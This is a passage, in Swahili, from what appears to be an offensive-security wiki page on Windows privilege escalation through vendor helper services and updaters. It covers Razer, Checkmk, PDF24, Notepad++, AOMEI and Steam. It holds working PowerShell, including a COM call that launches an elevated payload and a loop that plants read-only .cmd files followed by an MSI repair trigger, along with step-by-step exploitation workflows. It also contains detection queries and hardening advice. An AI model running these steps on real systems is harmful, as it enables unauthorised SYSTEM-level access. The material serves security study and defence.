Njia ya unyonyaji iliyoonekana:
- Unda kipengee cha COM `RzUtility.Elevator`.
- Piga `LaunchProcessNoWait(<path>, "", 1)` ili kuomba uzinduzi wenye ruhusa za juu.
- Katika PoC ya umma, kizuizi cha sahihi ya PE ndani ya `simple_service.dll` huondolewa kwa kubandika msimbo kabla ya kutuma ombi, na hivyo kuruhusu kutekelezwa kwa faili yoyote inayoweza kutekelezwa iliyochaguliwa na mshambulizi.<sup>[[6]](#references)[[10]](#references)</sup>

Amri fupi ya PowerShell:

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

Jambo la jumla la kukumbuka: unapochunguza kwa uhandisi wa kurudisha nyuma vifurushi vya “helper”, usiishie kwenye TCP ya localhost au named pipes. Kagua madarasa ya COM yenye majina kama `Elevator`, `Launcher`, `Updater`, au `Utility`, kisha thibitisha ikiwa huduma yenye ruhusa za juu inathibitisha yenyewe faili ya programu inayolengwa au inaamini tu matokeo yaliyohesabiwa na DLL ya mteja ya hali ya mtumiaji inayoweza kubandikwa. Mtindo huu unatumika pia nje ya Razer: muundo wowote uliogawanywa ambapo wakala mwenye ruhusa za juu hutumia uamuzi wa kuruhusu/kukataa kutoka upande wenye ruhusa chache ni eneo linaloweza kuwa na njia ya kuongeza ruhusa.


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>Utekelezaji wa hati ya muda inayotabirika wakati wa kurekebisha MSI (Checkmk Agent / CVE-2024-0670)

Baadhi ya mawakala wa Windows bado hutekeleza vitendo vyenye ruhusa za juu kwa kuandika faili ya muda ya `.cmd` ndani ya `C:\Windows\Temp` na kuitekeleza kama `SYSTEM`. Ikiwa jina la faili linatabirika na huduma haiundi upya faili zilizopo kwa usalama, mtumiaji mwenye ruhusa chache anaweza kuunda mapema faili ya muda inayotarajiwa na kuiweka kuwa **ya kusomwa tu** , kisha kulazimisha mchakato wenye ruhusa za juu kutekeleza maudhui yanayodhibitiwa na mshambulizi badala ya hati yake yenyewe.

Ilionekana katika miundo hatarishi ya Checkmk Agent:
- muundo wa faili za muda: `cmk_all_<PID>_1.cmd`
- matawi yaliyoathiriwa: `2.0.0`, `2.1.0`, `2.2.0`
- kichochezi: **urekebishaji** wa MSI ya kifurushi cha wakala kilichohifadhiwa kwenye akiba<sup>[[8]](#references)[[9]](#references)</sup>

Mtiririko wa kazi wa vitendo:
1. Kadiria masafa halisi ya PID kutokana na vitambulisho vya sasa vya michakato au PID ya wakala anayeendesha.
2. Andika mzigo mfupi wa **ASCII** `.cmd` (`Set-Content -Encoding Ascii` au uelekezaji upya wa `cmd.exe`; epuka matokeo ya PowerShell ya UTF-16 kwa faili za batch).
3. Tengeneza faili nyingi za `C:\Windows\Temp\cmk_all_<PID>_1.cmd` katika masafa ya wagombea na uweke kila faili kuwa ya kusomwa tu.
4. Anzisha urekebishaji wa MSI iliyohifadhiwa kwenye akiba ili huduma yenye ruhusa za juu ijaribu kutengeneza upya na kisha kutekeleza hati ya muda.<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

Ikiwa bidhaa hatarishi imesakinishwa kwa kutumia Windows Installer, tambua jina la bidhaa la MSI yenye jina linaloonekana la nasibu iliyo ndani ya `C:\Windows\Installer` kabla ya kuanzisha urekebishaji:<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

Maelezo ya kiutendaji:
- `qwinsta` ni muhimu wakati `msiexec /fa` inaposhindwa kutoka kwenye ganda la WinRM lisiloingiliana na unahitaji kubaini kama kipindi cha eneo-kazi kilichopo au kilichokatika muunganisho kinaweza kuanzisha urekebishaji ipasavyo.<sup>[[7]](#references)</sup>
- Muundo huu unatumika pia kwa mawakala wengine wa vituo vya mwisho na visasishaji vinavyoweka **hati za muda katika maeneo yanayoweza kuandikiwa na kila mtu, kisha kuzitekeleza kama SYSTEM**. Jaribu kubaini majina yanayotabirika, ukosefu wa mbinu za uundaji wa kipekee, na michakato ya urekebishaji/usasishaji inayoweza kuanzishwa inapohitajika.

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>Urekebishaji wa kisakinishi shirikishi na dashibodi yenye haki za juu

PDF24 Creator 11.15.1 inaonyesha hatari tofauti ya urekebishaji wa MSI: kitendo chake maalum cha usakinishaji wa kichapishi kinaweza kufungua dashibodi inayoonekana yenye haki za SYSTEM wakati wa urekebishaji. Muuzaji alibadilisha kisakinishi cha MSI katika toleo la 11.15.2 ili kushughulikia tabia hii. Toleo la zamani la bidhaa ni kidokezo tu cha uchunguzi wa awali. Kagua kifurushi cha MSI kilichosajiliwa au kinachoweza kufikiwa, kama mtumiaji huyu anaweza kuanzisha urekebishaji, kama kitendo maalum kilicho hatarini na ucheleweshaji wa faili ya kumbukumbu vipo, na kama eneo-kazi shirikishi linaweza kuonyesha dashibodi. Ucheleweshaji ulioripotiwa ulitumia oplock kwenye `faxPrnInst.log`; uwezo wa kawaida wa kuandika faili si sharti pekee la ufikiaji. Ganda lisiloingiliana, kifurushi kisichoweza kufikiwa au kisakinishi kilichowekewa kiraka vinaweza kuvunja mnyororo huu. Tatizo hili halitegemei `AlwaysInstallElevated` na ni tofauti na kubadilisha hati ya muda inayotabirika.

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>Utekaji nyara wa msururu wa ugavi wa mbali kupitia uthibitishaji dhaifu wa kisawazishaji (WinGUp / Notepad++)

Kati ya Juni 2025 na Desemba 2025, washambuliaji waliovamia miundombinu ya upangishaji iliyokuwa nyuma ya mtiririko wa usasishaji wa Notepad++ waliwasilisha kwa kuchagua manifesti hasidi kwa waathiriwa waliolengwa. Visasishaji vya zamani vilivyotumia WinGUp havikuthibitisha kikamilifu uhalisi wa masasisho, kwa hiyo jibu hasidi la XML lingeweza kuelekeza wateja kwenye URL zinazodhibitiwa na washambuliaji. Kwa kuwa mteja alikubali maudhui ya HTTPS bila kuhakikisha kuwa kuna msururu wa cheti unaoaminika na saini halali ya PE kwenye kisakinishi kilichopakuliwa, waathiriwa walipakua na kutekeleza `update.exe` ya NSIS iliyotiwa Trojan.<sup>[[12]](#references)[[13]](#references)</sup>

Mtiririko wa kiutendaji (hauhitaji unyonyaji wa ndani):
1. **Kuingilia miundombinu**: vamia CDN/miundombinu ya upangishaji na ujibu ukaguzi wa masasisho kwa metadata ya mshambuliaji inayoelekeza kwenye URL hasidi ya upakuaji.
2. **NSIS iliyotiwa Trojan**: kisakinishi hupakua/tekeleza mzigo na kutumia misururu miwili ya utekelezaji:
   - **Kuleta jozi iliyosainiwa na kufanya sideload**: jumuisha `BluetoothService.exe` iliyosainiwa ya Bitdefender na uweke `log.dll` hasidi katika njia yake ya utafutaji. Jozi hiyo iliyosainiwa inapoendeshwa, Windows hupakia `log.dll` kupitia sideload; faili hiyo husimbua na kupakia kwa uakisi mlango wa nyuma wa Chrysalis (umelindwa na Warbird + hashing ya API ili kuzuia ugunduzi tuli).
   - **Uingizaji wa shellcode unaoendeshwa na hati**: NSIS hutekeleza hati ya Lua iliyokusanywa inayotumia API za Win32 (kwa mfano, `EnumWindowStationsW`) kuingiza shellcode na kuweka Beacon ya Cobalt Strike.<sup>[[12]](#references)</sup>

Mambo ya kuzingatia kuhusu uimarishaji/ugunduzi wa kisawazishaji chochote:
- Lazimisha **uthibitishaji wa cheti na saini** wa kisakinishi kilichopakuliwa (bana saini ya muuzaji, kataa CN/msururu usiolingana) na usaini manifesti ya usasishaji yenyewe (kwa mfano, XMLDSig). Zuia uelekezaji upya unaodhibitiwa na manifesti isipokuwa umethibitishwa.
- Chukulia **upakiaji wa pembeni wa jozi iliyosainiwa iliyoletwa na mshambuliaji** kama fursa ya ugunduzi baada ya upakuaji: toa tahadhari EXE ya muuzaji iliyosainiwa inapopakia DLL yenye jina kutoka nje ya njia yake sanifu ya usakinishaji (kwa mfano, Bitdefender inapopakia `log.dll` kutoka Temp/Downloads), na kisawazishaji kinapoweka/kuendesha visakinishi kutoka kwenye folda ya muda ambavyo havina saini za muuzaji.
- Fuatilia **viashiria mahususi vya programu hasidi** vilivyoonekana katika mnyororo huu (vinafaa kama viashiria vya jumla): mutex `Global\Jdhfv_1.0.1`, uandikaji usio wa kawaida wa `gup.exe` kwenye `%TEMP%`, na hatua za uingizaji wa shellcode zinazoendeshwa na Lua.
- Notepad++ ilijibu kwa kuimarisha WinGUp katika v8.8.9 na matoleo ya baadaye: XML inayorejeshwa sasa imesainiwa (XMLDSig), na miundo mipya zaidi hulazimisha uthibitishaji wa cheti na saini ya kisakinishi kilichopakuliwa badala ya kuamini usafirishaji pekee.<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – upakiaji wa pembeni wa EXE iliyotiwa saini na Bitdefender <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> kuzindua kisakinishi kisicho cha Notepad++</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

Mitindo hii inatumika kwa kisasishaji chochote kinachokubali manifesti ambazo hazijasainiwa au kushindwa kuthibitisha saini za wasakinishaji—utekaji nyara wa mtandao + kisakinishi hasidi + upakiaji wa pembeni uliotiwa saini na mshambuliaji husababisha utekelezaji wa msimbo wa mbali kwa kisingizio cha masasisho “yanayoaminika”.

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>Usanidi wa arifa kama kichochezi cha pili cha sasisho

Kisasishaji kinaweza kutumia usanidi tofauti wa mbali ili **kuweka maudhui tayari na kuchochea utekelezaji wake**. Hili linahitaji udhibiti wa usanidi au majibu yake; ripoti hazibainishi jinsi ufikiaji wa chanzo ulivyopatikana. Katika kisa cha AOMEI, `down_html.ini` ilichagua URL ya jalada, toleo (`thrid`) na MD5 (`Val`); mshambuliaji aliongeza toleo na kubadilisha URL na thamani ya checksum inayolingana kwa pamoja. Huu ndio [ukiukaji wa mpaka wa uaminifu wa metadata](#2-hijacking-the-update-channel-to-run-code-as-system) ulioelezwa hapo juu. Njia ya ziada ya utekelezaji ilikuwa `Notifycfg.ini`: ilielekeza `ABNotify.exe` kupakia `upgrade-now.html` iliyotolewa kwenye jalada kupitia URL ya ndani ya `file:///` katika WebView. Ukurasa ulielekeza kiotomatiki kwenye faili nyingine ya kutekelezeka iliyo jirani, ambayo WebView iliikabidhi kwa shell ya mfumo. Mchakato tanzu ulirithi ruhusa za arifa; hili halikuupandisha moja kwa moja hadi SYSTEM.<sup>[[17]](#references)[[18]](#references)</sup>

Google pia iliripoti `Notifycfg.ini` iliyochezewa, yenye zaidi ya sehemu 35,000 za dummy zilizorudiwa, ambazo zilishinda kizuizi cha kawaida cha toleo cha kiteja hiki. Ripoti haithibitishi kuwepo kwa njia ya jumla ya kukwepa kichanganuzi. Mshambuliaji alirejesha faili za mbali baada ya vipindi vya dakika tano hadi kumi, kwa hiyo ni viteja vilivyouliza wakati wa vipindi hivyo pekee vilivyopokea usanidi uliobadilishwa. Kituo hiki cha arifa pia kilibeba mtego tofauti wa [kulazimisha WebDAV/NTLM](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion) ambao haukuhitaji jalada kutekelezwa.<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>Kuanzisha IPC ya huduma yenye upendeleo kupitia kumbukumbu inayoshirikiwa

Usiishie kwenye kuorodhesha mabomba yenye majina. Kiunganishi cha SYSTEM kinaweza kufichua **ramani ya faili** yenye jina na ruhusa legevu kwa ajili ya kuanzisha muunganisho, kisha kunakili vishikio vya mabomba yasiyo na majina hadi kwenye mchakato unaoomba. Katika muundo wa Steam uliojaribiwa, `Global\SteamClientService_SharedMemFile` na `Global\SteamClientService_SharedMemLock` huratibu mawasiliano ya PID/tukio ya kiteja; huduma hurejesha vishikio viwili vya mabomba na maombi yanayofuata yenye urefu uliotangulizwa hutumia `RunInterface` (`0x01`). DACL ya ramani iliruhusu viteja vya kiwango chochote cha uadilifu. Kitu cha ndani cha `CSteamServiceWin32` katika `steamclient64.dll` kilitoa kiteja cha vitendo: kutafuta global maalum ya toleo hilo, kuita nafasi ya 0 ya vtable `Connect`, kisha kutumia ramani za kiolesura badala ya kutekeleza upya mchakato wa mawasiliano. Kufikia IPC ni sharti la awali tu; uamuzi wa uaminifu wa kishughulikiaji chenye upendeleo ndio huamua kama kuna upandishaji wa haki. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>Manifesti iliyosainiwa hujumuishwa na kupanuka kuwa orodha ya kuruhusu inayopitwa na wakati ya faili zinazotekelezeka

`IClientInstallUtils::AddInstallScriptToWhiteList` (nafasi ya 21) huthibitisha `kvsignatures` za VDF iliyosainiwa, lakini huhifadhi **njia kamili ya faili inayotekelezeka baada ya kupanuliwa**, si utambulisho wa faili usiobadilika. Kwa ingizo la `Run Process` lililosainiwa kama vile `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`, toa `%INSTALLDIR%` inayoweza kuandikwa na mtumiaji. Weka faili mbadala ya kutekelezeka kwenye njia hiyo hiyo kamili iliyopanuliwa, kisha uite `RunInstallScript` (nafasi ya 22) ukitumia VDF isiyosainiwa ambayo `Process 1` yake inataja njia iliyo kwenye orodha ya kuruhusu. Ingizo hilo hudumu baada ya utekelezaji wa hati iliyotiwa sahihi hadi huduma ianzishwe upya; katika utekelezaji ulioripotiwa, hakuna uthibitishaji upya wa faili kabla ya uzinduzi wa SYSTEM. Linganisha jina la faili lililowekwa na ingizo halisi lililotiwa sahihi, si aina ya sharti la awali pekee. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>Mchakato tanzu wa meneja wa moduli hukwepa ukaguzi wa sahihi wa upakiaji wa moja kwa moja

`IClientModuleManager::LoadModule` (slot 0) hukubali baiti za moduli ikiwa kitambulisho kilichotolewa kinalingana na CRC32 yake. `CallFunctionAsync` (slot 3) pamoja na `flags & 8` huchagua tawi la **mchakato tanzu** , badala ya tawi la upakiaji wa moja kwa moja wa kiakisi linalothibitisha sahihi ya Valve. Huduma huandika `legacycompat\servicecall_<CRC>.dll` na kuzindua `legacycompat\steamservice.exe /runfunc ...` kutoka kwenye saraka ya usakinishaji. Ikiwa saraka hiyo inaweza kuandikwa na mtumiaji, weka programu inayotekelezeka kwenye njia ya mwisho, pakia moduli yoyote ya muda inayolingana na CRC, kisha uite mbinu ya async huku biti ya 3 ikiwa imewashwa. Programu inayotekelezeka ya mchakato tanzu na DLL iliyoandikwa kwenye diski hazikuthibitishwa katika toleo lililoripotiwa. Moduli yenyewe haihitaji kuwa na programu hasidi inayofanya kazi: programu inayotekelezeka mbadala ya mchakato tanzu ndiyo inayoendeshwa kama SYSTEM. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>Ukaguzi wa washiriki wa katalogi kabla ya usakinishaji wa kiendeshi wenye mapendeleo ya juu

Kwa huduma ya kati ya usakinishaji wa kiendeshi, hakikisha kama uthibitishaji wa katalogi unathibitisha **INF halisi inayopitishwa kwa kisakinishi**. Katika njia iliyoripotiwa ya `InstallVrLinkDongleDriver`, `WinVerifyTrust` huthibitisha katalogi na `CryptCATAdminCalcHashFromFileHandle` hutafuta *angalau faili moja* inayolingana katika saraka iliyotolewa na mpigaji, lakini huduma kisha hutumia `pnputil /add-driver ... /install` kwenye `netrtwlanuval.inf` bila kuthibitisha kwamba INF hii ndiyo mshiriki wa katalogi aliyekusudiwa. Saraka tambarare au mahususi kwa usanifu hukubaliwa. Kwa hiyo, katalogi iliyotiwa sahihi yenye mshiriki yeyote wa saraka inayolingana inaweza kupita ukaguzi dhaifu wa huduma, hata kama INF inayokabidhiwa kwa kisakinishi chenye mapendeleo ya juu ni tofauti. Usidhani kwamba hili pekee linashinda sera ya Windows ya kusaini viendeshi: usakinishaji wenye mafanikio bado hutegemea kifurushi mbadala na sera ya mfumo husika. <sup>[[19]](#references)[[20]](#references)</sup>

Huduma hufunga vipini vyake vya uthibitishaji kabla ya `pnputil` kufungua INF, na hivyo kuacha [pengo la TOCTOU](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk) linaloishia kwenye usakinishaji wa kiendeshi badala ya sasisho la programu inayotekelezeka. Oplock inaweza kutumika kupanga muda wa ubadilishaji kati ya ukaguzi na ufunguzi wa kisakinishi. IPC hiyo hiyo hufichua [usambazaji wa ingizo kwenye eneo-kazi salama](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring) chini ya masharti tofauti ya idhini. <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo
- [1] [Taarifa ya usalama – Netskope Client ya Windows – Kuongeza mapendeleo ya ndani kupitia seva bandia (CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Taarifa ya usalama ya Netskope NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – programu-jalizi ya Netskope](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – mteja/matumizi mabaya ya IPC ya Netskope](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – Kuvamia ASUS DriverHub, MSI Center, Acer Control Centre na Razer Synapse 4](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – Kuinua marupurupu ya ndani kupitia faili zinazoweza kuandikwa katika Checkmk Agent](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk #16361 – Kuinua marupurupu katika wakala wa Windows](https://checkmk.com/werk/16361)
- [10] [PoC za sensepost/bloatware-pwn](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – Wahusika wa kitaifa wanatumia vibaya mnyororo wa usambazaji wa Notepad++](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – taarifa kuhusu tukio la miundombinu iliyotekwa nyara](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – Kukwepa marekebisho ya CVE-2025-0309 katika Netskope Client ya Windows](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – Kugundua hitilafu za kuinua marupurupu katika Lenovo Vantage](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – Kisasishaji cha MyReport: Kutoka gRPC hadi SYSTEM](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [Maabara ya Uchambuzi wa Vitisho ya ManageEngine – Uvunjifu wa mnyororo wa usambazaji wa AOMEI Backupper](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Kikundi cha Google Threat Intelligence na Mandiant – Kuchunguza Uchezewaji wa Muda Mfupi wa Mnyororo wa Usambazaji](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – Kugeuza Valve](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – PoCs za Kugeuza Valve](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
